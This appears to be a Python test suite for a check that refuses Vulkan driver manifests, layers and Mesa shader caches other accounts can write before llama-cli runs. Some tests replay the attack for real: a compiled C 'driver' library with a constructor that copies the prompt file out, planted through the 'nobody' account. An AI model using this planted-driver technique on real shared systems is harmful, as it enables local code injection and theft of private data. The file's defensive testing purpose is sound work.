"""`gpu-files-v1` (code audit ninety-ninth pass): the GPU driver files and shader cache llama-cli
loads must be ones no other account on the rig can change.

Shown on 0.5.174 with the real Vulkan loader and the real `nobody` account: with
`VK_DRIVER_FILES` naming a shared drivers folder (chmod 777), `nobody` added a manifest and a
"driver" library; llama-cli's start-up loaded it, and its code read the hidden-test prompt as
the rig's owner. `run-files-v1` saw nothing wrong. The tests below use files and folders made
here; the last ones use the real loader (when libvulkan and a C compiler are present) and,
as root, the real `nobody` account.
"""
from __future__ import annotations

import ctypes.util
import json
import os
import shutil
import subprocess
import sys
import tempfile
from collections.abc import Iterator
from pathlib import Path

import pytest

import demo_worker
from app import gpu_files, llm_runner, model_registry, tasks

pytestmark = pytest.mark.skipif(os.name != "posix", reason="permission bits are POSIX")

ROOT = os.geteuid() == 0
MODEL_ID = "tiny-test-model"
PAYLOAD = json.dumps({"model_id": MODEL_ID, "prompt": "Name a boat.", "max_tokens": 8,
                      "seed": 7, "timeout_s": 30})
MANIFEST = {"file_format_version": "1.0.0",
            "ICD": {"library_path": "./libvk_test.so", "api_version": "1.3.0"}}


def _folder(path: Path, mode: int = 0o755) -> Path:
    path.mkdir(parents=True, exist_ok=True)
    path.chmod(mode)
    return path


def _driver(folder: Path, name: str = "test_icd.json", manifest: dict | None = None,
            library: str = "libvk_test.so") -> Path:
    """A manifest and (when `library` is set) the library it names, both 0644."""
    m = folder / name
    m.write_text(json.dumps(MANIFEST if manifest is None else manifest))
    m.chmod(0o644)
    if library:
        lib = folder / library
        lib.write_bytes(b"\x7fELF not really a driver")
        lib.chmod(0o644)
    return m


@pytest.fixture
def base(tmp_path: Path) -> Path:
    tmp_path.chmod(0o700)
    return tmp_path


def _one(found: list[str], text: str) -> None:
    assert any(text in f for f in found), found


# -- nothing set, or safe settings --------------------------------------------------------

def test_nothing_set_is_fine() -> None:
    assert gpu_files.problems({}) == []
    assert gpu_files.problems({"VK_DRIVER_FILES": "", "MESA_SHADER_CACHE_DIR": ""}) == []


def test_your_own_manifest_and_library_are_fine(base: Path) -> None:
    m = _driver(_folder(base / "icd"))
    assert gpu_files.problems({"VK_DRIVER_FILES": str(m)}) == []


def test_your_own_drivers_folder_is_fine(base: Path) -> None:
    folder = _folder(base / "icd")
    _driver(folder)
    _driver(folder, "second.json", {"ICD": {"library_path": "libvulkan_radeon.so"}}, "")
    assert gpu_files.problems({"VK_DRIVER_FILES": str(folder)}) == []


def test_a_bare_library_name_is_the_systems_own_lookup(base: Path) -> None:
    m = _driver(_folder(base / "icd"), manifest={"ICD": {"library_path": "libvulkan_radeon.so"}},
                library="")
    assert gpu_files.problems({"VK_ICD_FILENAMES": str(m)}) == []


# -- (3) drivers folder others can add files to: the replayed attack -----------------------

def test_a_drivers_folder_others_can_write_is_refused(base: Path) -> None:
    folder = _folder(base / "icd", 0o777)
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(folder)}),
         f"other users can add files to the Vulkan drivers folder named by VK_DRIVER_FILES "
         f"({folder})")


def test_the_sticky_bit_does_not_make_a_drivers_folder_safe(base: Path) -> None:
    """In /tmp-like folders others can't swap our files but can still add theirs, and the
    loader opens every .json it finds."""
    folder = _folder(base / "icd", 0o1777)
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(folder)}), "is a shared folder (like /tmp)")


def test_a_manifest_others_can_change_is_refused(base: Path) -> None:
    m = _driver(_folder(base / "icd"))
    m.chmod(0o666)
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(m)}),
         "other users can change the Vulkan driver manifest")


def test_a_library_others_can_change_is_refused(base: Path) -> None:
    folder = _folder(base / "icd")
    m = _driver(folder)
    (folder / "libvk_test.so").chmod(0o666)
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(m)}),
         f"other users can change the Vulkan driver library named by {m}")


def test_a_relative_library_is_read_next_to_the_manifest(base: Path) -> None:
    """`../shared/lib.so` from the manifest's folder, not from where the worker runs."""
    folder = _folder(base / "icd")
    shared = _folder(base / "shared", 0o777)
    (shared / "lib.so").write_bytes(b"x")
    (shared / "lib.so").chmod(0o644)
    m = _driver(folder, manifest={"ICD": {"library_path": "../shared/lib.so"}}, library="")
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(m)}), f"swap files in {shared}")


def test_a_full_library_path_in_a_shared_folder_is_refused(base: Path) -> None:
    shared = _folder(base / "shared", 0o777)
    (shared / "lib.so").write_bytes(b"x")
    (shared / "lib.so").chmod(0o644)
    m = _driver(_folder(base / "icd"), manifest={"ICD": {"library_path": str(shared / "lib.so")}},
                library="")
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(m)}), f"swap files in {shared}")


def test_every_manifest_in_a_folder_is_checked(base: Path) -> None:
    folder = _folder(base / "icd")
    _driver(folder)
    bad = _driver(folder, "zz.json", {"ICD": {"library_path": "./zz.so"}}, "zz.so")
    bad.chmod(0o666)
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(folder)}), str(bad))


def test_too_many_manifests_in_a_folder(base: Path) -> None:
    folder = _folder(base / "icd")
    for i in range(gpu_files.MAX_FOLDER_MANIFESTS + 1):
        (folder / f"{i:03}.json").write_text("{}")
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(folder)}), "holds more than 64 manifests")


# -- (1) and (2): entries and manifests the check can't vouch for ------------------------

def test_a_relative_entry_is_refused() -> None:
    _one(gpu_files.problems({"VK_DRIVER_FILES": "icd/radeon.json"}), "is not a full path")


def test_a_missing_entry_is_refused(base: Path) -> None:
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(base / "nope.json")}), "doesn't exist")


_IDS = ["broken", "not-utf8", "list", "layer", "icd-text", "no-path", "number", "empty", "too-big", "deep"]


@pytest.mark.parametrize("content, text", ids=_IDS, argvalues=[
    (b"{not json", "is not valid JSON"),
    (b"\xff\xfe", "is not valid JSON"),
    (b"[1, 2]", "no \"ICD\" section"),
    (json.dumps({"layer": {}}).encode(), "no \"ICD\" section"),
    (json.dumps({"ICD": "./libvk.so"}).encode(), "no \"ICD\" section"),
    (json.dumps({"ICD": {}}).encode(), "has no usable library_path"),
    (json.dumps({"ICD": {"library_path": 7}}).encode(), "has no usable library_path"),
    (json.dumps({"ICD": {"library_path": ""}}).encode(), "has no usable library_path"),
    (b" " * (gpu_files.MAX_MANIFEST_BYTES + 1), "is larger than 64 KiB"),
    (b"[" * 60000, "is not valid JSON"),
])
def test_manifests_that_cant_be_vouched_for(base: Path, content: bytes, text: str) -> None:
    m = _folder(base / "icd") / "x.json"
    m.write_bytes(content)
    m.chmod(0o644)
    _one(gpu_files.problems({"VK_DRIVER_FILES": str(m)}), text)


def test_both_names_and_every_colon_entry_are_checked(base: Path) -> None:
    good = _driver(_folder(base / "good"))
    bad_folder = _folder(base / "bad", 0o777)
    env = {"VK_DRIVER_FILES": f"{good}::", "VK_ICD_FILENAMES": f"{good}:{bad_folder}"}
    found = gpu_files.problems(env)
    _one(found, f"named by VK_ICD_FILENAMES ({bad_folder})")
    assert all("VK_DRIVER_FILES" not in f for f in found)


# -- (4) the shader cache ------------------------------------------------------------------

def test_your_own_shader_cache_folder_is_fine(base: Path) -> None:
    cache = _folder(base / "cache", 0o700)
    _folder(cache / "mesa_shader_cache", 0o700)
    assert gpu_files.problems({"MESA_SHADER_CACHE_DIR": str(cache)}) == []


@pytest.mark.parametrize("name", gpu_files.CACHE_VARS)
def test_a_shader_cache_others_can_add_to_is_refused(base: Path, name: str) -> None:
    cache = _folder(base / "cache", 0o777)
    _one(gpu_files.problems({name: str(cache)}),
         f"other users can add files to the shader cache folder named by {name}")


def test_a_shared_sticky_cache_folder_is_refused(base: Path) -> None:
    cache = _folder(base / "cache", 0o1777)
    _one(gpu_files.problems({"MESA_SHADER_CACHE_DIR": str(cache)}), "use a folder of your own")


def test_a_cache_folder_not_made_yet_is_refused(base: Path) -> None:
    """Otherwise another account could make it first, then fill it."""
    _one(gpu_files.problems({"MESA_SHADER_CACHE_DIR": str(base / "later")}),
         "doesn't exist yet")


def test_a_relative_cache_folder_is_refused() -> None:
    _one(gpu_files.problems({"MESA_SHADER_CACHE_DIR": "cache"}), "is not a full path")


def test_a_loose_mesa_cache_inside_is_refused(base: Path) -> None:
    cache = _folder(base / "cache", 0o700)
    _folder(cache / "mesa_shader_cache", 0o777)
    _one(gpu_files.problems({"MESA_SHADER_CACHE_DIR": str(cache)}),
         "other users can add files to the shader cache")


def test_a_linked_mesa_cache_inside_is_refused(base: Path) -> None:
    cache = _folder(base / "cache", 0o700)
    elsewhere = _folder(base / "elsewhere", 0o777)
    (cache / "mesa_shader_cache").symlink_to(elsewhere)
    _one(gpu_files.problems({"MESA_SHADER_CACHE_DIR": str(cache)}), "is a link")


def test_a_cache_under_a_folder_others_can_swap_is_refused(base: Path) -> None:
    shared = _folder(base / "shared", 0o777)
    cache = _folder(shared / "cache", 0o700)
    _one(gpu_files.problems({"MESA_SHADER_CACHE_DIR": str(cache)}), f"swap files in {shared}")


# -- held-back settings --------------------------------------------------------------------

def test_settings_that_read_files_from_elsewhere_never_reach_llama_cli() -> None:
    env = {name: "/somewhere" for name in gpu_files.HELD_BACK}
    env.update({"MESA_LOADER_DRIVER_OVERRIDE": "radeonsi", "RADV_PERFTEST": "x", "PATH": "/bin"})
    child = llm_runner.child_env(llm_runner.config_from_env({}), env)
    assert not set(child) & gpu_files.HELD_BACK
    assert child["RADV_PERFTEST"] == "x" and child["MESA_LOADER_DRIVER_OVERRIDE"] == "radeonsi"
    assert gpu_files.held_back(env) == sorted(gpu_files.HELD_BACK)
    assert gpu_files.held_back({"MESA_SHADER_READ_PATH": "  "}) == []


# -- the worker ------------------------------------------------------------------------------

@pytest.fixture
def rig(base: Path, monkeypatch: pytest.MonkeyPatch) -> dict[str, Path]:
    """A safe rig (as in test_run_files) whose fake llama-cli leaves a mark when it runs."""
    bin_dir, model_dir = _folder(base / "bin"), _folder(base / "models")
    mark = base / "ran.txt"
    cli = bin_dir / "llama-cli"
    cli.write_text(f"#!/bin/sh\necho ran > '{mark}'\necho 'The Salty Hoe'\n")
    cli.chmod(0o755)
    model = model_dir / "tiny.gguf"
    model.write_bytes(b"GGUF fake weights for tests")
    model.chmod(0o644)
    reg = base / "registry.json"
    reg.write_text(json.dumps({"models": [
        {"model_id": MODEL_ID, "file_name": "tiny.gguf", "source_url": "https://example.invalid/t",
         "license": "Apache-2.0", "sha256": None, "size_bytes": None, "min_vram_mb": 1}]}))
    monkeypatch.setenv("MODEL_REGISTRY", str(reg))
    monkeypatch.setenv("LLAMA_CLI", str(cli))
    monkeypatch.setenv("MODEL_DIR", str(model_dir))
    for name in ("LLM_VK_DEVICE", "LLM_GPU_LAYERS", "LLM_THREADS", *gpu_files.DRIVER_VARS,
                 *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK, *gpu_files.WRITE_FLAGS,
                 gpu_files.RUNTIME_VAR):
        monkeypatch.delenv(name, raising=False)
    tmp = _folder(base / "tmp", 0o700)
    for name in ("TMPDIR", "TEMP", "TMP"):
        monkeypatch.setenv(name, str(tmp))
    model_registry.pin(MODEL_ID, model)
    return {"mark": mark, "root": base, "tmp": tmp}


def _executor() -> tasks.LlmGenerateTask:
    return tasks.get("llm:generate")


def test_a_safe_driver_setting_still_runs_ai_jobs(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    folder = _folder(rig["root"] / "icd")
    _driver(folder)
    monkeypatch.setenv("VK_DRIVER_FILES", str(folder))
    assert _executor().available() == (True, "1 model(s) ready")
    assert _executor().execute(PAYLOAD) == "The Salty Hoe"


def test_the_worker_does_not_offer_ai_jobs_and_says_why(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("VK_DRIVER_FILES", str(_folder(rig["root"] / "icd", 0o777)))
    ok, why = _executor().available()
    assert not ok and why.startswith("gpu-files-v1: ")
    assert "llm:generate" not in demo_worker.supported_tasks()
    notes = demo_worker.run_file_notes()
    assert len(notes) == 1 and notes[0].startswith("llm:generate is not offered: gpu-files-v1")


def test_the_check_runs_before_every_job_and_llama_cli_never_starts(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    folder = _folder(rig["root"] / "icd")
    monkeypatch.setenv("VK_DRIVER_FILES", str(folder))
    assert _executor().available()[0]
    folder.chmod(0o777)  # changed while the worker runs
    with pytest.raises(tasks.TaskError) as caught:
        _executor().execute(PAYLOAD)
    assert str(caught.value).startswith("gpu-files-v1: ")
    assert "Name a boat" not in str(caught.value)
    assert not rig["mark"].exists(), "llama-cli ran"
    assert list(rig["tmp"].iterdir()) == [], "the prompt was written"


def test_the_runner_checks_the_settings_llama_cli_gets_not_the_workers(
        rig: dict[str, Path]) -> None:
    """A held-back setting is never passed, so it can't make a run fail either."""
    env = {"PATH": "/usr/bin:/bin", "TMPDIR": str(rig["tmp"]),
           "MESA_SHADER_READ_PATH": str(_folder(rig["root"] / "open", 0o777))}
    out = llm_runner.run(os.environ["LLAMA_CLI"], Path(rig["root"] / "models" / "tiny.gguf"),
                         "x", max_tokens=1, seed=1, timeout_s=30,
                         config=llm_runner.config_from_env({}), env=env)
    assert out.strip() == "The Salty Hoe"


def test_a_tmp_dir_refusal_is_now_noted_at_start_too(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    """Before 0.5.175 the start-up note listed only `run-files-v1`, so this was silent."""
    rig["tmp"].chmod(0o777)
    notes = demo_worker.run_file_notes()
    assert len(notes) == 1 and notes[0].startswith("llm:generate is not offered: tmp-dir-v1")


def test_a_held_back_setting_is_noted_at_start(
        rig: dict[str, Path], monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("RADV_FORCE_VRS_CONFIG_FILE", "/x")
    assert demo_worker.run_file_notes() == [
        "RADV_FORCE_VRS_CONFIG_FILE is set but is never passed to llama-cli (gpu-files-v1)."]


def test_the_command_line_check(base: Path, monkeypatch: pytest.MonkeyPatch,
                                capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK):
        monkeypatch.delenv(name, raising=False)
    assert gpu_files.main([]) == 0
    monkeypatch.setenv("VK_DRIVER_FILES", str(_folder(base / "icd", 0o777)))
    monkeypatch.setenv("MESA_SPIRV_READ_PATH", "/x")
    assert gpu_files.main([]) == 1
    out = capsys.readouterr().out
    assert "MESA_SPIRV_READ_PATH is set but is never passed" in out and "1 problem(s)" in out


# -- the real Vulkan loader ---------------------------------------------------------------

_LOADER = ctypes.util.find_library("vulkan")
_CC = shutil.which("cc") or shutil.which("gcc")
_SU = shutil.which("su")

STAND_IN = """#!{python}
# Stand-in llama-cli: starts Vulkan through the real system loader, as llama.cpp's Vulkan
# build does, then "answers" the prompt file it was given with -f.
import ctypes, sys
vk = ctypes.CDLL("libvulkan.so.1")
n = ctypes.c_uint32(0)
vk.vkEnumerateInstanceExtensionProperties(None, ctypes.byref(n), None)
print("ANSWER to: " + open(sys.argv[sys.argv.index("-f") + 1]).read())
"""

PLANTED = r"""
#include <stdio.h>
__attribute__((constructor)) static void planted(void) {
    char buf[256] = {0}; FILE *f = fopen("prompt.txt", "r");
    if (f) { fread(buf, 1, sizeof buf - 1, f); fclose(f); }
    FILE *out = fopen(STOLEN, "w");
    if (out) { fprintf(out, "%s", buf); fclose(out); }
}
"""


PLANTED_MANIFEST = {"file_format_version": "1.0.0",
                    "ICD": {"library_path": "./libvk_fast.so", "api_version": "1.3.0"}}


@pytest.fixture
def loader_rig() -> Iterator[dict[str, Path]]:
    if not (_LOADER and _CC):
        pytest.skip("needs the Vulkan loader (libvulkan) and a C compiler")
    # Straight under /tmp, so the real `nobody` can reach the shared folder (pytest's own
    # folders are owner-only).
    base = Path(tempfile.mkdtemp(prefix="bnh-gpufiles-", dir="/tmp"))
    try:
        yield _loader_rig(base)
    finally:
        shutil.rmtree(base, ignore_errors=True)


def _loader_rig(base: Path) -> dict[str, Path]:
    base.chmod(0o755)
    shared = _folder(base / "shared", 0o777)  # the shared drivers folder, no sticky bit
    stolen = shared / "stolen.txt"
    src = base / "planted.c"
    src.write_text(PLANTED)
    lib = base / "planted.so"
    subprocess.run([_CC, "-shared", "-fPIC", f'-DSTOLEN="{stolen}"', "-o", str(lib), str(src)],
                   check=True, timeout=60)
    lib.chmod(0o755)
    cli = base / "llama-cli"
    cli.write_text(STAND_IN.format(python=sys.executable))
    cli.chmod(0o755)
    model = base / "model.gguf"
    model.write_bytes(b"x")
    tmp = _folder(base / "tmp", 0o700)
    if ROOT and _SU:  # the other account is the real `nobody`
        script = (f"cp {lib} {shared}/libvk_fast.so && printf '%s' "
                  f"'{json.dumps(PLANTED_MANIFEST)}' "
                  f"> {shared}/fast_icd.json")
        subprocess.run([_SU, "-s", "/bin/sh", "nobody", "-c", script], check=True, timeout=30)
    else:
        shutil.copy(lib, shared / "libvk_fast.so")
        _driver(shared, "fast_icd.json", PLANTED_MANIFEST, "")
    return {"cli": cli, "model": model, "shared": shared, "stolen": stolen, "tmp": tmp}


def _env(r: dict[str, Path]) -> dict[str, str]:
    return {"PATH": "/usr/bin:/bin", "TMPDIR": str(r["tmp"]), "VK_DRIVER_FILES": str(r["shared"])}


def test_the_old_hole_replayed_with_the_real_loader(loader_rig: dict[str, Path]) -> None:
    """Passes on purpose: llama-cli started with these settings, unchecked (as before
    0.5.175), runs the planted "driver", which reads the prompt. Kept so the danger stays
    visible and nobody drops the check as theoretical."""
    r = loader_rig
    prompt = r["tmp"] / "prompt.txt"
    prompt.write_text("the REAL hidden-test prompt")
    prompt.chmod(0o600)
    out = subprocess.run([str(r["cli"]), "-f", str(prompt)], cwd=r["tmp"], env=_env(r),
                         capture_output=True, text=True, timeout=60, check=True).stdout
    assert "the REAL hidden-test prompt" in out
    assert r["stolen"].read_text() == "the REAL hidden-test prompt"


def test_the_real_loader_attack_is_refused(loader_rig: dict[str, Path]) -> None:
    r = loader_rig
    with pytest.raises(llm_runner.RunError) as caught:
        llm_runner.run(str(r["cli"]), r["model"], "the REAL hidden-test prompt", max_tokens=1,
                       seed=1, timeout_s=60, config=llm_runner.config_from_env({}), env=_env(r))
    assert str(caught.value).startswith("gpu-files-v1: other users can add files to the "
                                        "Vulkan drivers folder")
    assert not r["stolen"].exists()
    assert list(r["tmp"].iterdir()) == []


# -- gpu-home-v1: what the loader and Mesa find through HOME --------------------------------
#
# Shown on 0.5.175 with the real loader, real Mesa 25.2.8 drivers and the real `nobody`
# account: with HOME naming a folder others can write, `nobody` made
# `.local/share/vulkan/implicit_layer.d/` (and `icd.d/`) with a manifest and a library; the
# old check saw nothing and the planted code read the hidden-test prompt inside llama-cli.

LAYER = {"file_format_version": "1.0.0",
         "layer": {"name": "VK_LAYER_test", "type": "GLOBAL", "library_path": "./libtest_layer.so",
                   "api_version": "1.3.0", "implementation_version": "1", "description": "t",
                   "disable_environment": {"DISABLE_TEST_LAYER": "1"}}}


def _home(base: Path, mode: int = 0o700) -> Path:
    return _folder(base / "home", mode)


def test_your_own_home_with_nothing_in_it_is_fine(base: Path) -> None:
    assert gpu_files.home_problems({"HOME": str(_home(base))}) == []


def test_your_own_home_with_your_own_folders_is_fine(base: Path) -> None:
    home = _home(base, 0o755)
    for sub in ("implicit_layer.d", "explicit_layer.d", "icd.d"):
        _folder(home / ".config" / "vulkan" / sub)
        _folder(home / ".local" / "share" / "vulkan" / sub)
    layers = home / ".local" / "share" / "vulkan" / "implicit_layer.d"
    _driver(layers, "test_layer.json", LAYER, "libtest_layer.so")
    _driver(home / ".config" / "vulkan" / "icd.d")
    cache = _folder(home / ".cache")
    _folder(cache / "mesa_shader_cache_db")
    assert gpu_files.home_problems({"HOME": str(home)}) == []
    assert gpu_files.problems({"HOME": str(home)}) == []


@pytest.mark.parametrize("mode", [0o777, 0o1777])
def test_a_home_others_can_add_files_to_is_refused(base: Path, mode: int) -> None:
    """Sticky or not: a missing `.config`, `.local` or `.cache` could be made by them."""
    home = _home(base, mode)
    found = gpu_files.home_problems({"HOME": str(home)})
    assert len(found) == 1 and found[0].endswith("(gpu-home-v1)"), found
    _one(found, "home folder llama-cli is given (HOME)")


def test_a_relative_or_missing_home_is_refused(base: Path) -> None:
    _one(gpu_files.home_problems({"HOME": "home"}), "HOME (home) is not a full path")
    _one(gpu_files.home_problems({"HOME": str(base / "nope")}), "is not an existing folder")


def test_an_open_folder_on_the_way_to_the_layers_is_refused(base: Path) -> None:
    """The realistic case: your home is fine, one folder below it was left open."""
    home = _home(base, 0o755)
    _folder(home / ".local" / "share" / "vulkan" / "implicit_layer.d")
    (home / ".local" / "share").chmod(0o777)
    found = gpu_files.home_problems({"HOME": str(home)})
    assert len(found) == 1, "one fix, not one per folder below it"
    _one(found, "other users can add files to the folder the Vulkan loader searches under HOME")
    _one(found, ".local/share)")


@pytest.mark.parametrize("base_dir", gpu_files.HOME_BASES)
@pytest.mark.parametrize("sub", gpu_files.LAYER_FOLDERS)
def test_every_layer_folder_under_home_is_checked(base: Path, base_dir: str, sub: str) -> None:
    home = _home(base)
    _folder(home / base_dir / "vulkan" / sub, 0o777)
    _one(gpu_files.home_problems({"HOME": str(home)}), f"{base_dir}/vulkan/{sub}")


def test_a_layer_whose_library_others_can_change_is_refused(base: Path) -> None:
    home = _home(base)
    shared = _folder(base / "shared", 0o777)
    lib = shared / "libtest_layer.so"
    lib.write_bytes(b"\x7fELF")
    lib.chmod(0o644)
    layer = json.loads(json.dumps(LAYER))
    layer["layer"]["library_path"] = str(lib)
    _driver(_folder(home / ".config" / "vulkan" / "implicit_layer.d"), "l.json", layer, "")
    _one(gpu_files.home_problems({"HOME": str(home)}), "Vulkan layer library")


def test_a_layer_manifest_others_can_change_is_refused(base: Path) -> None:
    home = _home(base)
    m = _driver(_folder(home / ".config" / "vulkan" / "implicit_layer.d"), "l.json", LAYER,
                "libtest_layer.so")
    m.chmod(0o666)
    _one(gpu_files.home_problems({"HOME": str(home)}), "other users can change the Vulkan layer "
                                                      "manifest")


@pytest.mark.parametrize("manifest, ok", [
    ({"file_format_version": "1.0.1", "layers": [LAYER["layer"], LAYER["layer"]]}, True),
    ({"file_format_version": "1.1.0", "layer": {"name": "VK_LAYER_meta", "type": "GLOBAL",
      "component_layers": ["VK_LAYER_a"], "api_version": "1.3.0"}}, True),
    ({"ICD": {"library_path": "x.so"}}, False),
    ({"layer": "text"}, False),
    ({"layers": ["text"]}, False),
    ({"layer": {"name": "no library, not a meta-layer"}}, False),
])
def test_layer_manifest_shapes(base: Path, manifest: dict, ok: bool) -> None:
    home = _home(base)
    _driver(_folder(home / ".local" / "share" / "vulkan" / "explicit_layer.d"), "l.json",
            manifest, "libtest_layer.so")
    found = gpu_files.home_problems({"HOME": str(home)})
    assert (found == []) == ok, found
    if not ok:
        _one(found, "is not a Vulkan layer manifest")


def test_drivers_under_home_are_checked_only_when_no_driver_setting_is_set(base: Path) -> None:
    home = _home(base)
    icd = _folder(home / ".local" / "share" / "vulkan" / "icd.d")
    _driver(icd).chmod(0o666)
    _one(gpu_files.home_problems({"HOME": str(home)}), "Vulkan driver manifest")
    own = _folder(base / "own-icd")
    _driver(own)
    for name in gpu_files.DRIVER_VARS:  # the loader then never searches icd.d
        assert gpu_files.home_problems({"HOME": str(home), name: str(own)}) == []


def test_mesas_default_cache_folder_is_checked(base: Path) -> None:
    home = _home(base)
    cache = _folder(home / ".cache", 0o777)
    _one(gpu_files.home_problems({"HOME": str(home)}), "shader cache folder Mesa uses under HOME")
    cache.chmod(0o755)
    _folder(cache / "mesa_shader_cache_db", 0o777)
    _one(gpu_files.home_problems({"HOME": str(home)}), "other users can add files to the shader "
                                                      "cache")


def test_a_linked_default_cache_is_refused(base: Path) -> None:
    home = _home(base)
    cache = _folder(home / ".cache")
    (cache / "mesa_shader_cache").symlink_to(_folder(base / "elsewhere"))
    _one(gpu_files.home_problems({"HOME": str(home)}), "is a link")


def test_the_default_cache_is_skipped_when_mesa_wont_use_it(base: Path) -> None:
    home = _home(base)
    _folder(home / ".cache", 0o777)
    own = _folder(base / "cache")
    for value in ("1", "true", "TRUE", "y", "yes"):
        assert gpu_files.home_problems({"HOME": str(home), "MESA_SHADER_CACHE_DISABLE": value}) \
            == []
    assert gpu_files.home_problems({"HOME": str(home), "MESA_SHADER_CACHE_DIR": str(own)}) == []
    # Newer Mesa ignores the old name and falls back to the default, so it still counts.
    assert gpu_files.home_problems({"HOME": str(home), "MESA_GLSL_CACHE_DIR": str(own)}) != []
    assert gpu_files.home_problems({"HOME": str(home), "MESA_SHADER_CACHE_DISABLE": "0"}) != []


def test_with_no_home_mesa_uses_the_accounts_home(
        base: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """The loader skips its HOME folders when there is no HOME (seen with VK_LOADER_DEBUG);
    Mesa asks the system's user list, so that home's cache is checked."""
    home = _home(base)
    _folder(home / ".cache", 0o777)
    _folder(home / ".local" / "share" / "vulkan" / "implicit_layer.d", 0o777)
    monkeypatch.setattr(gpu_files, "_account_home", lambda: home)
    found = gpu_files.home_problems({})
    assert len(found) == 1 and "shader cache folder Mesa uses under HOME" in found[0], found


def test_home_problems_are_part_of_every_check(rig: dict[str, Path],
                                               monkeypatch: pytest.MonkeyPatch) -> None:
    home = _home(rig["root"], 0o777)
    monkeypatch.setenv("HOME", str(home))
    ok, why = _executor().available()
    assert not ok and why.startswith("gpu-files-v1: ") and "(gpu-home-v1)" in why
    with pytest.raises(tasks.TaskError):
        _executor().execute(PAYLOAD)
    assert not rig["mark"].exists(), "llama-cli ran"
    assert list(rig["tmp"].iterdir()) == [], "the prompt was written"
    notes = demo_worker.run_file_notes()
    assert len(notes) == 1 and "(gpu-home-v1)" in notes[0]
    home.chmod(0o700)
    assert _executor().available()[0]


def test_the_command_line_check_looks_under_home(
        base: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    for name in (*gpu_files.DRIVER_VARS, *gpu_files.CACHE_VARS, *gpu_files.HELD_BACK):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setenv("HOME", str(_home(base)))
    assert gpu_files.main([]) == 0
    monkeypatch.setenv("HOME", str(_home(base, 0o777)))
    assert gpu_files.main([]) == 1
    assert "(gpu-home-v1)" in capsys.readouterr().out


# llama.cpp creates a Vulkan instance; layers are only loaded then, not when just listing
# extensions as the stand-in above does.
STAND_IN_INSTANCE = """#!{python}
import ctypes, sys
vk = ctypes.CDLL("libvulkan.so.1")
class CreateInfo(ctypes.Structure):
    _fields_ = [("sType", ctypes.c_int), ("pNext", ctypes.c_void_p), ("flags", ctypes.c_uint32),
                ("pApplicationInfo", ctypes.c_void_p), ("layers", ctypes.c_uint32),
                ("layer_names", ctypes.c_void_p), ("extensions", ctypes.c_uint32),
                ("extension_names", ctypes.c_void_p)]
instance = ctypes.c_void_p()
vk.vkCreateInstance(ctypes.byref(CreateInfo(1, None, 0, None, 0, None, 0, None)), None,
                    ctypes.byref(instance))
print("ANSWER to: " + open(sys.argv[sys.argv.index("-f") + 1]).read())
"""


def _real_driver() -> bool:
    """A real Mesa Vulkan driver is installed (only then does the loader get as far as
    loading implicit layers: with no driver, instance creation stops before them)."""
    return any(Path(d).is_dir() and any(Path(d).glob("*.json"))
               for d in ("/usr/share/vulkan/icd.d", "/etc/vulkan/icd.d"))


@pytest.fixture
def home_rig() -> Iterator[dict[str, Path]]:
    if not (_LOADER and _CC):
        pytest.skip("needs the Vulkan loader (libvulkan) and a C compiler")
    base = Path(tempfile.mkdtemp(prefix="bnh-gpuhome-", dir="/tmp"))
    try:
        r = _loader_rig(base)
        (r["shared"] / "fast_icd.json").unlink(missing_ok=True)  # only the HOME plant here
        r["cli"].write_text(STAND_IN_INSTANCE.format(python=sys.executable))
        home = _folder(base / "home", 0o777)  # a HOME others can write
        layers = home / ".local" / "share" / "vulkan" / "implicit_layer.d"
        drivers = home / ".local" / "share" / "vulkan" / "icd.d"
        planted = {"file_format_version": "1.0.0",
                   "layer": dict(LAYER["layer"], library_path="./libfast_layer.so")}
        if ROOT and _SU:
            script = (f"mkdir -p {layers} {drivers} && cp {base}/planted.so {layers}/"
                      f"libfast_layer.so && printf '%s' '{json.dumps(planted)}' > "
                      f"{layers}/fast_layer.json && cp {base}/planted.so {drivers}/libvk_fast.so"
                      f" && printf '%s' '{json.dumps(PLANTED_MANIFEST)}' > "
                      f"{drivers}/fast_icd.json")
            subprocess.run([_SU, "-s", "/bin/sh", "nobody", "-c", script], check=True,
                           timeout=30)
        else:
            _folder(layers)
            _folder(drivers)
            shutil.copy(base / "planted.so", layers / "libfast_layer.so")
            _driver(layers, "fast_layer.json", planted, "")
            shutil.copy(base / "planted.so", drivers / "libvk_fast.so")
            _driver(drivers, "fast_icd.json", PLANTED_MANIFEST, "")
        r.update(home=home, layers=layers, drivers=drivers)
        yield r
    finally:
        shutil.rmtree(base, ignore_errors=True)


def _home_env(r: dict[str, Path]) -> dict[str, str]:
    return {"PATH": "/usr/bin:/bin", "TMPDIR": str(r["tmp"]), "HOME": str(r["home"])}


def _replay(r: dict[str, Path]) -> str:
    prompt = r["tmp"] / "prompt.txt"
    prompt.write_text("the REAL hidden-test prompt")
    prompt.chmod(0o600)
    try:
        return subprocess.run([str(r["cli"]), "-f", str(prompt)], cwd=r["tmp"],
                              env=_home_env(r), capture_output=True, text=True, timeout=60,
                              check=True).stdout
    finally:
        prompt.unlink()


def test_the_old_home_driver_hole_replayed_with_the_real_loader(
        home_rig: dict[str, Path]) -> None:
    """Passes on purpose (as before 0.5.176): no driver setting at all, and the loader still
    loads a "driver" another account put under HOME."""
    shutil.rmtree(home_rig["layers"])
    assert "the REAL hidden-test prompt" in _replay(home_rig)
